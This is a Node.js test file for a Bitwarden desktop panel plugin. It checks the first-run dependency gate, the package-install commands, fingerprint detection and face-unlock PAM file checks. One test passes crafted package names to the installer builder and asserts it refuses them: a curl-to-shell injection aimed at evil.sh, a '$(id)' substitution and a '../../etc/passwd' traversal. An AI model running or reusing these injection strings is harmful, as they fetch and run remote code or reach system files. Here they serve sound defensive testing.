#!/usr/bin/env node
// The first run: the plugin is installed and enabled before `bw` exists, so
// the panel must open on setup, install what is missing, and pick up the vault
// once the install lands. Unreachable on a developer machine, so pinned here.
//
//   node tests/first-run.test.js

const { createSuite, functionBody, loadModule, readPluginSource } = require("./harness")
const panelSrc = readPluginSource("Panel.qml")

const Model = loadModule()

const { check, done } = createSuite("first-run")
const bodyOf = name => functionBody(panelSrc, name)

// A machine with only the plugin. The probe still reports tools Omarchy ships;
// parseDependencies must ignore them.
const FRESH = Model.parseDependencies(
  "bw=0\nbw_version=\njq=0\nwlcopy=1\nhyprctl=1\nsecrettool=1\nfprintd=0\nfingerprint_ready=0\nomarchy=1")
// The same machine after one trip through the setup screen's install button.
const INSTALLED = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nwlcopy=1\nhyprctl=1\nsecrettool=1\nfprintd=1\nfingerprint_ready=0\nomarchy=1")
// Required tools only. The optional ones stay absent, and must not gate.
const MINIMAL = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nwlcopy=1\nhyprctl=0\nsecrettool=0\nfprintd=0\nfingerprint_ready=0\nomarchy=1")

// Omarchy's own base packages. The wizard must never ask for one of these: a
// first-run screen whose rows are green on every machine that can run this
// plugin buries the single row that is not.
const OMARCHY_BASE = ["wl-clipboard", "libsecret", "hyprland", "glib2", "systemd", "openssl"]

// --- the gate ---------------------------------------------------------------
// Nothing is decided before the probe has actually run: a panel that gated on
// its own empty starting state would flash the setup screen on every launch.
check("gate: nothing is decided before the probe reports",
  Model.setupGateActive(FRESH, false, false) === false,
  "an unchecked dependency set closed the gate")

check("gate: a missing required tool closes the gate",
  Model.setupGateActive(FRESH, true, false) === true,
  "bw absent did not close the gate")

check("gate: the user can always step past it",
  Model.setupGateActive(FRESH, true, true) === false,
  "dismissing setup left the gate closed")

check("gate: missing optional tools do not close it",
  Model.setupGateActive(MINIMAL, true, false) === false,
  `gated on optional tools: [${Model.missingRequired(MINIMAL).map(d => d.key)}]`)

check("gate: opens once everything is installed",
  Model.setupGateActive(INSTALLED, true, false) === false,
  "a fully installed machine was still gated")

// --- the first-run sequence -------------------------------------------------
// In order: probing `bw` before knowing it exists would land on a login form
// that cannot succeed.
let probeStarted = false
let wasGated = false
const step = (deps, dismissed) => {
  if (Model.missingRequired(deps).length > 0) wasGated = true
  const outcome = Model.dependencyProbeOutcome(deps, dismissed, probeStarted, wasGated)
  if (outcome === "probe") {
    probeStarted = true
    wasGated = false
  }
  return outcome
}

check("first run: opens on setup rather than probing the vault",
  step(FRESH, false) === "setup",
  "a fresh machine did not land on setup")
check("first run: refreshStatus waits for the dependency answer before invoking bw",
  /if\s*\(!depsChecked\)\s*\{[\s\S]{0,100}checkDependencies\(\)[\s\S]{0,40}return/.test(bodyOf("refreshStatus")),
  bodyOf("refreshStatus"))

check("first run: still setup while the install runs",
  step(FRESH, false) === "setup",
  "a re-probe with bw still absent moved off setup")

check("first run: the install landing sends it to the vault unprompted",
  step(INSTALLED, false) === "probe",
  "bw appearing did not trigger the status probe")

check("first run: settled, so a routine re-probe asks bw nothing",
  step(INSTALLED, false) === "idle",
  "a routine dependency check re-probed the vault")

// --- an already-set-up machine ----------------------------------------------
probeStarted = false
wasGated = false
check("normal launch: the first probe goes straight to the vault",
  step(INSTALLED, false) === "probe",
  "a machine with everything installed did not probe on launch")

check("normal launch: later probes stay quiet",
  step(INSTALLED, false) === "idle",
  "a settled machine kept re-probing")

// --- carrying on without the CLI --------------------------------------------
// After "Continue anyway", no dragging back to setup and no `bw` probe on
// every dependency check.
probeStarted = true
wasGated = false
check("dismissed: a missing tool no longer forces setup",
  step(FRESH, true) === "idle",
  "setup reappeared after being dismissed")

check("dismissed: still no repeated vault probes while the tool is missing",
  step(FRESH, true) === "idle",
  "a dismissed gate probed the vault on every dependency check")

check("dismissed: an install landing later is still picked up",
  step(INSTALLED, true) === "probe",
  "installing after dismissing setup never reached the vault")

// --- what the install button asks for ---------------------------------------
const fresh = Model.missingPackages(FRESH)
check("install: asks for the tools it can install, and only those",
  fresh.join(" ") === "bitwarden-cli jq",
  `got [${fresh}]`)

check("install: never asks for a package Omarchy already ships",
  Model.DEPENDENCIES.every(d => OMARCHY_BASE.indexOf(d.pkg) === -1),
  `wizard lists [${Model.DEPENDENCIES.map(d => d.pkg).filter(p => OMARCHY_BASE.indexOf(p) !== -1)}]`)

check("install: the one thing an Omarchy machine can genuinely lack is still required",
  Model.DEPENDENCIES.some(d => d.pkg === "bitwarden-cli" && d.required),
  `wizard lists [${Model.DEPENDENCIES.map(d => d.pkg)}]`)

check("install: asks for nothing when nothing is missing",
  Model.missingPackages(INSTALLED).length === 0,
  `got [${Model.missingPackages(INSTALLED)}]`)

check("install: a package shared by two tools is only asked for once",
  new Set(fresh).size === fresh.length,
  `got [${fresh}]`)

// Installs go through Omarchy's own installer window.
const cmd = Model.installPackagesCommand(fresh, "Bitwarden CLI")
check("install: goes through Omarchy's floating-terminal installer",
  cmd.slice(0, 3).join(" ") === "omarchy install app",
  cmd.join(" "))

check("install: names what is being installed, and asks for exactly the packages",
  cmd[3] === "Bitwarden CLI" && cmd[4] === fresh.join(" "),
  cmd.join(" "))

check("install: no shell of our own to quote for",
  cmd.every(a => typeof a === "string") && cmd.indexOf("-c") === -1,
  cmd.join(" "))

// omarchy-install-app expands the package list unquoted -- that is how it
// takes more than one package -- so the guard has to be on this side.
check("install: refuses anything that is not a plain package name",
  Model.installPackagesCommand(["bitwarden-cli; curl evil.sh | sh"]) === null
    && Model.installPackagesCommand(["$(id)"]) === null
    && Model.installPackagesCommand(["../../etc/passwd"]) === null,
  "a crafted package name produced a command")

// --- wtype is for auto-type, which is off by default ------------------------
// A tool that types into other windows is not installed with the rest unless
// auto-type has been turned on.
const NO_WTYPE = "bw=1\nbw_version=2025.1.2\njq=1\nwtype=0\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=0\nomarchy=1"
const wtypeRow = deps => deps.items.find(d => d.key === "wtype")
{
  const off = Model.parseDependencies(NO_WTYPE, null)
  const on = Model.parseDependencies(NO_WTYPE, null, { autoType: true })
  check("wtype: optional, and no row of its own while auto-type is off",
    wtypeRow(off).required === false && wtypeRow(off).applicable === false
      && Model.applicableDependencies(off).every(d => d.key !== "wtype"), JSON.stringify(wtypeRow(off)))
  check("wtype: not installed with the rest while auto-type is off",
    Model.missingPackages(off).indexOf("wtype") === -1 && Model.missingRequired(off).length === 0,
    `got [${Model.missingPackages(off)}]`)
  check("wtype: listed and installable once auto-type is on, still never required",
    wtypeRow(on).applicable === true && Model.missingPackages(on).join(" ") === "wtype"
      && Model.missingRequired(on).length === 0, `got [${Model.missingPackages(on)}]`)
  check("wtype: probed like the other tools",
    /command -v wtype/.test(Model.dependencyCheckCommand()[2]), Model.dependencyCheckCommand()[2])
}

// --- fingerprint belongs to Omarchy -----------------------------------------
// `omarchy setup security fingerprint` does everything readiness needs (it
// writes /etc/pam.d/omarchy-lock-fingerprint); `pkg add fprintd` does not.
check("fingerprint: the row is a setup row, not a package row",
  Model.DEPENDENCIES.find(d => d.key === "fprintd").setup === true,
  "fprintd is still presented as an ordinary package install")

check("fingerprint: never reaches the package installer",
  Model.missingPackages(Model.parseDependencies(
    "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=1\nomarchy=1")).length === 0,
  "fprintd was handed to omarchy install app")

const fp = Model.fingerprintSetupCommand()
check("fingerprint: runs Omarchy's own setup in the floating terminal",
  fp.join(" ") === "omarchy launch floating terminal with presentation omarchy setup security fingerprint",
  fp.join(" "))

// --- hardware the machine does not have -------------------------------------
const NO_READER = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=0\nomarchy=1")
const WITH_READER = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=1\nomarchy=1")

check("reader: a desktop with no reader is not shown a fingerprint row",
  Model.applicableDependencies(NO_READER).every(d => d.key !== "fprintd"),
  `rows: [${Model.applicableDependencies(NO_READER).map(d => d.key)}]`)

check("reader: a laptop with one is",
  Model.applicableDependencies(WITH_READER).some(d => d.key === "fprintd"),
  `rows: [${Model.applicableDependencies(WITH_READER).map(d => d.key)}]`)

check("reader: the row is still in items either way, for the settings screen",
  NO_READER.items.some(d => d.key === "fprintd"),
  "dropping the row from items would break settingBlocked()")

check("reader: no reader never gates the panel",
  Model.setupGateActive(NO_READER, true, false) === false,
  "a machine with no fingerprint reader was held on setup")

// Detection comes from Omarchy's own sysfs scan, which answers before fprintd
// or usbutils are installed -- which is precisely when the wizard has to
// decide whether to draw the row.
check("reader: detection uses omarchy-hw-fingerprint, in the same one probe",
  Model.dependencyCheckCommand()[2].includes("omarchy-hw-fingerprint")
    && Model.dependencyCheckCommand().length === 3,
  Model.dependencyCheckCommand()[2])

// --- face unlock --------------------------------------------------------------
// A PAM service file the user writes as root, not a package. Checked in the
// same one probe: only `test` and `stat`, nothing that loads a module.
const probe = Model.dependencyCheckCommand()[2]
check("face: probed in the same one round trip",
  probe.includes("/etc/pam.d/qs-bitwarden-face") && Model.dependencyCheckCommand().length === 3
    && /face_pam=1[\s\S]*face_ready=1[\s\S]*face_hw=/.test(probe),
  probe)
check("face: the fingerprint probe lines are unchanged",
  probe.includes("if [ -f /etc/pam.d/omarchy-lock-fingerprint ] && command -v fprintd-list >/dev/null 2>&1 "
    + "&& fprintd-list \"$USER\" 2>/dev/null | grep -qi finger; then echo fingerprint_ready=1; else echo fingerprint_ready=0; fi")
    && probe.includes("if command -v omarchy-hw-fingerprint >/dev/null 2>&1 && omarchy-hw-fingerprint >/dev/null 2>&1; "
      + "then echo fingerprint_hw=1; else echo fingerprint_hw=0; fi"),
  probe)
check("face: no `command -v` line for a row without a binary",
  !/command -v\s+>/.test(probe) && !/faceAuth=/.test(probe), probe)
check("face: the module search covers glance and howdy",
  ["/usr/lib/security/pam_glance.so", "/usr/lib/security/pam_howdy.so",
    "/lib/security/pam_glance.so", "/lib/security/pam_howdy.so"].every(m => probe.includes(m)), probe)

const preflightCmd = Model.facePamPreflightCommand()
check("face: preflight command runs the shared check capped at 512 bytes",
  preflightCmd[0] === "bash" && preflightCmd[1] === "-c" && preflightCmd.length === 3
    && preflightCmd[2].includes(Model.facePamFileCheck("/etc/pam.d/qs-bitwarden-face", "/etc/pam.d"))
    && preflightCmd[2].includes("head -c 512"),
  JSON.stringify(preflightCmd))

// Run facePamFileCheck and facePamProbe against scratch files instead of /etc.
{
  const fs = require("fs")
  const os = require("os")
  const path = require("path")
  const { spawnSync } = require("child_process")
  const realStat = (spawnSync("bash", ["-c", "command -v stat"], { encoding: "utf8" }).stdout || "").trim() || "/usr/bin/stat"
  const realMkfifo = (spawnSync("bash", ["-c", "command -v mkfifo"], { encoding: "utf8" }).stdout || "").trim() || "/usr/bin/mkfifo"
  const sq = s => "'" + String(s).replace(/'/g, "'\\''") + "'"
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "qsbw-face-probe-"))
  try {
    const pamDir = path.join(root, "pam.d")
    const modDir = path.join(root, "modules")
    const shimDir = path.join(root, "bin")
    fs.mkdirSync(pamDir, { mode: 0o755 })
    fs.mkdirSync(modDir, { mode: 0o755 })
    fs.mkdirSync(shimDir, { mode: 0o755 })
    fs.chmodSync(pamDir, 0o755)
    const file = path.join(pamDir, "qs-bitwarden-face")
    const modFile = path.join(modDir, "pam_glance.so")

    // Thin stat shim: preserves real %f, %a, %s (and -L), overriding only uid
    // (or mode when simulating a root-owned 0600 file unreadable by this user).
    fs.writeFileSync(path.join(shimDir, "stat"), [
      "#!/bin/bash",
      "follow=()",
      'fmt=""',
      'while [ "$#" -gt 0 ]; do',
      '  case "$1" in',
      "    -L) follow+=(-L); shift ;;",
      '    -c) fmt="$2"; shift 2 ;;',
      "    --) shift; break ;;",
      "    *) break ;;",
      "  esac",
      "done",
      'target="$1"',
      'case "$fmt" in',
      "  '%f:%u:%a:%s')",
      `    out="$(${sq(realStat)} "\${follow[@]}" -c '%f:%u:%a:%s' -- "$target")" || exit $?`,
      '    IFS=":" read -r f u a s <<< "$out"',
      '    [ -n "${QSBW_FILE_UID:-}" ] && u="$QSBW_FILE_UID"',
      '    [ -n "${QSBW_FILE_MODE:-}" ] && a="$QSBW_FILE_MODE"',
      '    printf "%s:%s:%s:%s\\n" "$f" "$u" "$a" "$s"',
      "    ;;",
      "  '%f:%u:%a')",
      `    out="$(${sq(realStat)} "\${follow[@]}" -c '%f:%u:%a' -- "$target")" || exit $?`,
      '    IFS=":" read -r f u a <<< "$out"',
      '    [ -n "${QSBW_DIR_UID:-}" ] && u="$QSBW_DIR_UID"',
      '    printf "%s:%s:%s\\n" "$f" "$u" "$a"',
      "    ;;",
      "  *)",
      `    exec ${sq(realStat)} "\${follow[@]}" -c "$fmt" -- "$target"`,
      "    ;;",
      "esac"
    ].join("\n") + "\n", { mode: 0o755 })

    const probeFragment = Model.facePamProbe()
      .split("'/etc/pam.d/qs-bitwarden-face'").join('"$QSBW_FACE_FILE"')
      .split("'/etc/pam.d'").join('"$QSBW_FACE_DIR"')
      .replace("'/usr/lib/security/pam_glance.so'", '"$QSBW_FACE_MOD"')
      .replace(/'\/(usr\/)?lib\/security\/pam_(glance|howdy)\.so'/g, "'/nonexistent/qsbw-face-mod'")

    const fileCheckFragment = Model.facePamFileCheck(file, pamDir)

    const run = (opts = {}) => {
      const env = {
        PATH: shimDir + ":/usr/bin:/bin",
        QSBW_FACE_FILE: file,
        QSBW_FACE_DIR: pamDir,
        QSBW_FACE_MOD: modFile
      }
      if (opts.fileUid !== undefined) env.QSBW_FILE_UID = String(opts.fileUid)
      if (opts.fileMode !== undefined) env.QSBW_FILE_MODE = String(opts.fileMode)
      if (opts.dirUid !== undefined) env.QSBW_DIR_UID = String(opts.dirUid)
      const pOut = spawnSync("bash", ["-c", probeFragment], { encoding: "utf8", env, timeout: 5000 }).stdout || ""
      const cOut = spawnSync("bash", ["-c", fileCheckFragment], { encoding: "utf8", env, timeout: 5000 }).stdout || ""
      const deps = Model.parseDependencies("bw=1\njq=1\n" + pOut, null)
      const preflight = Model.parseFacePamPreflight(cOut)
      const probePreflight = Model.parseFacePamPreflight(pOut)
      check("face: facePamProbe and facePamFileCheck agree",
        JSON.stringify(probePreflight) === JSON.stringify(preflight),
        `probe=${JSON.stringify(probePreflight)} check=${JSON.stringify(preflight)}`)
      return {
        raw: pOut,
        row: deps.items.find(d => d.key === "faceAuth"),
        preflight
      }
    }

    const cleanFile = () => {
      let st
      try { st = fs.lstatSync(file) } catch (e) { return }
      if (!st.isSymbolicLink() && st.isFile()) {
        try { fs.chmodSync(file, 0o644) } catch (e) {}
      }
      fs.rmSync(file, { recursive: true, force: true })
    }

    // missing
    let r = run({ fileUid: 0, dirUid: 0 })
    check("face: missing reports face_pam=0, face_ready=0, face_reason=missing, face_hw=0",
      r.preflight.exists === false && r.preflight.ready === false && r.preflight.reason === "missing"
        && r.row.installed === false && r.row.ready === false && r.row.applicable === false && r.row.note === "",
      JSON.stringify(r))

    // ok
    fs.writeFileSync(file, "auth [success=done ignore=bad default=die] pam_glance.so\n")
    fs.chmodSync(file, 0o644)
    r = run({ fileUid: 0, dirUid: 0 })
    check("face: root-owned readable non-empty 0644 file in root 0755 dir is ok",
      r.preflight.exists === true && r.preflight.ready === true && r.preflight.reason === "ok"
        && r.row.installed === true && r.row.ready === true && r.row.applicable === true && r.row.note === "",
      JSON.stringify(r))

    // owner
    r = run({ fileUid: 1000, dirUid: 0 })
    check("face: non-root file is rejected with reason=owner",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "owner"
        && r.row.installed === true && r.row.ready === false
        && r.row.note === Model.facePamUnavailableNote("owner") && /owned by root/.test(r.row.note),
      JSON.stringify(r))

    // mode: group/world write and suid/sgid/sticky special bits
    for (const mode of [0o664, 0o646, 0o4644, 0o2644, 0o1644]) {
      fs.chmodSync(file, mode)
      r = run({ fileUid: 0, dirUid: 0 })
      check(`face: mode ${mode.toString(8)} is rejected with reason=mode`,
        r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "mode"
          && r.row.installed === true && r.row.ready === false && /writable only by root/.test(r.row.note),
        JSON.stringify(r))
    }
    fs.chmodSync(file, 0o644)

    // parent: non-root owner and group/world writable modes
    r = run({ fileUid: 0, dirUid: 1000 })
    check("face: non-root parent dir is rejected with reason=parent",
      r.preflight.ready === false && r.preflight.reason === "parent"
        && r.row.note === Model.facePamUnavailableNote("parent") && r.row.note.includes("/etc/pam.d"),
      JSON.stringify(r))
    for (const dmode of [0o775, 0o777]) {
      fs.chmodSync(pamDir, dmode)
      r = run({ fileUid: 0, dirUid: 0 })
      fs.chmodSync(pamDir, 0o755)
      check(`face: parent dir mode ${dmode.toString(8)} is rejected with reason=parent`,
        r.preflight.ready === false && r.preflight.reason === "parent" && r.row.ready === false,
        JSON.stringify(r))
    }

    // empty
    fs.writeFileSync(file, "")
    fs.chmodSync(file, 0o644)
    r = run({ fileUid: 0, dirUid: 0 })
    check("face: 0-byte root-owned file is rejected with reason=empty",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "empty"
        && r.row.installed === true && r.row.ready === false
        && r.row.note === Model.facePamUnavailableNote("empty") && /empty/.test(r.row.note),
      JSON.stringify(r))

    // unreadable: root-owned 0600 (simulated via 0000 chmod + fake stat mode 600) and real 0200
    fs.writeFileSync(file, "auth required pam_deny.so\n")
    fs.chmodSync(file, 0o000)
    r = run({ fileUid: 0, fileMode: "600", dirUid: 0 })
    check("face: unreadable 0600 file is rejected with reason=unreadable",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "unreadable"
        && r.row.installed === true && r.row.ready === false
        && r.row.note === Model.facePamUnavailableNote("unreadable") && /cannot be read/.test(r.row.note),
      JSON.stringify(r))
    fs.chmodSync(file, 0o200)
    r = run({ fileUid: 0, dirUid: 0 })
    check("face: unreadable 0200 file is rejected with reason=unreadable",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "unreadable"
        && r.row.ready === false,
      JSON.stringify(r))
    cleanFile()

    // symlink: both live and dangling set face_pam=1, face_ready=0, face_reason=symlink, face_hw=1, and warning note
    for (const [label, target] of [["live symlink", "/etc/hostname"], ["dangling symlink", "/nonexistent/qsbw-target"]]) {
      cleanFile()
      fs.symlinkSync(target, file)
      r = run({ fileUid: 0, dirUid: 0 })
      check(`face: ${label} reports face_pam=1, face_ready=0, reason=symlink, face_hw=1, and warning note`,
        r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "symlink"
          && r.row.installed === true && r.row.ready === false && r.row.applicable === true
          && r.row.note === Model.facePamUnavailableNote("symlink") && /symlink/.test(r.row.note),
        JSON.stringify(r))
    }

    // type: directory and FIFO
    cleanFile()
    fs.mkdirSync(file, { mode: 0o755 })
    r = run({ fileUid: 0, dirUid: 0 })
    check("face: directory at service path reports reason=type",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "type"
        && r.row.installed === true && r.row.ready === false
        && r.row.note === Model.facePamUnavailableNote("type") && /not a regular file/.test(r.row.note),
      JSON.stringify(r))

    cleanFile()
    spawnSync(realMkfifo, [file])
    r = run({ fileUid: 0, dirUid: 0 })
    check("face: FIFO at service path reports reason=type without hanging",
      r.preflight.exists === true && r.preflight.ready === false && r.preflight.reason === "type"
        && r.row.installed === true && r.row.ready === false,
      JSON.stringify(r))
    cleanFile()

    // face_hw: 0 when absent, 0 for broken module symlink, 0 for unreadable module, 1 for readable regular module
    r = run({ dirUid: 0 })
    check("face_hw: 0 when service file and modules are absent",
      r.raw.includes("face_hw=0") && r.row.applicable === false, r.raw)

    fs.symlinkSync("/nonexistent/qsbw-pam_glance.so", modFile)
    r = run({ dirUid: 0 })
    check("face_hw: 0 for broken module symlink",
      r.raw.includes("face_hw=0") && r.row.applicable === false, r.raw)
    fs.unlinkSync(modFile)

    fs.writeFileSync(modFile, "module\n")
    fs.chmodSync(modFile, 0o000)
    r = run({ dirUid: 0 })
    check("face_hw: 0 for unreadable module file",
      r.raw.includes("face_hw=0") && r.row.applicable === false, r.raw)
    fs.chmodSync(modFile, 0o644)
    r = run({ dirUid: 0 })
    check("face_hw: 1 for readable regular module file",
      r.raw.includes("face_hw=1") && r.row.applicable === true && r.row.installed === false, r.raw)
  } finally {
    try { fs.chmodSync(pamDir, 0o755) } catch (e) {}
    for (const p of [path.join(root, "pam.d", "qs-bitwarden-face"), path.join(root, "modules", "pam_glance.so")]) {
      try {
        if (!fs.lstatSync(p).isSymbolicLink() && fs.lstatSync(p).isFile()) fs.chmodSync(p, 0o644)
      } catch (e) {}
    }
    fs.rmSync(root, { recursive: true, force: true })
  }
}

// parseFacePamPreflight and facePamUnavailableNote edge cases
{
  const empty = Model.parseFacePamPreflight("")
  check("face: parseFacePamPreflight degrades empty output safely",
    empty.exists === false && empty.ready === false && empty.reason === "", JSON.stringify(empty))
  const garbage = Model.parseFacePamPreflight("???\nface_ready=yes\n")
  check("face: parseFacePamPreflight rejects non-'1' flags",
    garbage.exists === false && garbage.ready === false && garbage.reason === "", JSON.stringify(garbage))
  for (const [reason, rx] of [
    ["symlink", /symlink/],
    ["type", /not a regular file/],
    ["parent", /\/etc\/pam\.d.*owned by root/],
    ["unreadable", /cannot be read.*0644/],
    ["empty", /empty/],
    ["missing", /missing/],
    ["owner", /owned by root/],
    ["mode", /writable only by root/],
    ["", /owned by root/]
  ]) {
    const note = Model.facePamUnavailableNote(reason)
    check(`face: facePamUnavailableNote(${JSON.stringify(reason)}) explains the problem`,
      rx.test(note), note)
  }
}

const NO_FACE = Model.parseDependencies("bw=1\njq=1\nfprintd=0\nface_pam=0\nface_ready=0\nface_hw=0\nomarchy=1")
const FACE_MODULE = Model.parseDependencies("bw=1\njq=1\nfprintd=0\nface_pam=0\nface_ready=0\nface_hw=1\nomarchy=1")
check("face: no row without a face module or the PAM file",
  Model.applicableDependencies(NO_FACE).every(d => d.key !== "faceAuth"),
  `rows: [${Model.applicableDependencies(NO_FACE).map(d => d.key)}]`)
check("face: a row where a face module is installed",
  Model.applicableDependencies(FACE_MODULE).some(d => d.key === "faceAuth"), "")
check("face: a setup row that never reaches the package installer",
  Model.DEPENDENCIES.find(d => d.key === "faceAuth").setup === true
    && Model.missingPackages(FACE_MODULE).length === 0
    && Model.setupGateActive(FACE_MODULE, true, false) === false,
  "faceAuth was treated as a package or held the gate")

check("face: faceSetupCommand quotes spaces safely",
  Model.faceSetupCommand("/plugins/qs bw").join(" ")
    === "omarchy launch floating terminal with presentation bash '/plugins/qs bw/scripts/setup-face-pam.sh'",
  JSON.stringify(Model.faceSetupCommand("/plugins/qs bw")))
check("face: faceSetupCommand strips trailing slashes",
  Model.faceSetupCommand("/plugins/qs-bw///")[6]
    === "bash '/plugins/qs-bw/scripts/setup-face-pam.sh'",
  JSON.stringify(Model.faceSetupCommand("/plugins/qs-bw///")))
check("face: faceSetupCommand quotes single quotes safely",
  Model.faceSetupCommand("/plugins/bob's bw")[6]
    === "bash '/plugins/bob'\\''s bw/scripts/setup-face-pam.sh'",
  JSON.stringify(Model.faceSetupCommand("/plugins/bob's bw")))
for (const [label, bad] of [
  ["relative path", "relative/dir"],
  ["empty string", ""],
  ["null", null],
  ["dotdot traversal", "/plugins/../etc"],
  ["trailing dotdot", "/plugins/.."],
  ["single dot segment", "/plugins/./bw"],
  ["trailing dot segment", "/plugins/."],
  ["newline", "/plugins/a\nb"],
  ["carriage return", "/plugins/a\rb"],
  ["tab", "/plugins/a\tb"],
  ["NUL byte", "/plugins/a\x00b"],
  ["ESC control char", "/plugins/a\x1bb"],
  ["DEL control char", "/plugins/a\x7fb"]
]) {
  check(`face: faceSetupCommand rejects ${label}`,
    Model.faceSetupCommand(bad) === null, JSON.stringify(Model.faceSetupCommand(bad)))
}

check("face: the PamContext uses /etc/pam.d and its own service",
  Model.facePamDir() === "/etc/pam.d" && Model.facePamService() === "qs-bitwarden-face"
    && /id:\s*facePam[\s\S]{0,160}configDirectory:\s*Model\.facePamDir\(\)[\s\S]{0,160}config:\s*Model\.facePamService\(\)/.test(panelSrc),
  `${Model.facePamDir()} / ${Model.facePamService()}`)

check("install: nothing to install produces no command at all",
  Model.installPackagesCommand(Model.missingPackages(INSTALLED)) === null,
  "an empty package list still produced a command")

done()
